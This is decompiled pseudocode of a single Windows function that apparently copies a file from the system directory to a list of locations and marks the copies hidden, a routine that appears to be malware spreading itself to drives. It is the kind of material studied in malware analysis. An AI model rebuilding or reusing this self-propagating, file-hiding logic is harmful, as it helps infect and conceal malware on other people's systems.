extern char g_4033bc;
extern char g_4033cc;
extern char g_4033d8;
extern char g_4033e8;
extern char g_404000;
extern char g_4260bc0;

int VM_1()
{
    char v0;  // [bp-0x414]
    char v1;  // [bp-0x314]
    void* v2;  // [bp-0x210]
    char v3;  // [bp-0x20c]
    char v4;  // [bp-0x10c]
    unsigned int v6;  // eax

    GetSystemDirectoryA(&v1, 0x100);
    strcat(&v1, &g_4033bc);
    for (v2 = 0; !((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=(0x404000<32> + (Load(addr=stack_base-528, size=4, endness=Iend_LE) * 0x4<32>)), size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) & 64); v2 += 1)
    {
        memset(&v3, NULL, 0x100);
        memset(&v4, NULL, 0x100);
        memset(&v0, NULL, 0x100);
        strcpy(&v3, *((int *)((char *)&g_404000 + 0x4 * v2)));
        strcpy(&v4, *((int *)((char *)&g_404000 + 0x4 * v2)));
        strcat(&v3, &g_4033cc);
        strcat(&v4, &g_4033d8);
        v6 = CopyFileA(&v1, &v3, 0);
        g_4260bc0 = v6;
        if (!((char)[D] x86g_calculate_eflags_all(0xf<32>, Load(addr=0x4260bc0<32>, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) & 64))
        {
            sprintf(&v0, &g_4033e8);
            SetFileAttributesA(&v3, 8194);
            SetFileAttributesA(&v4, 8194);
        }
    }
    return 0;
}
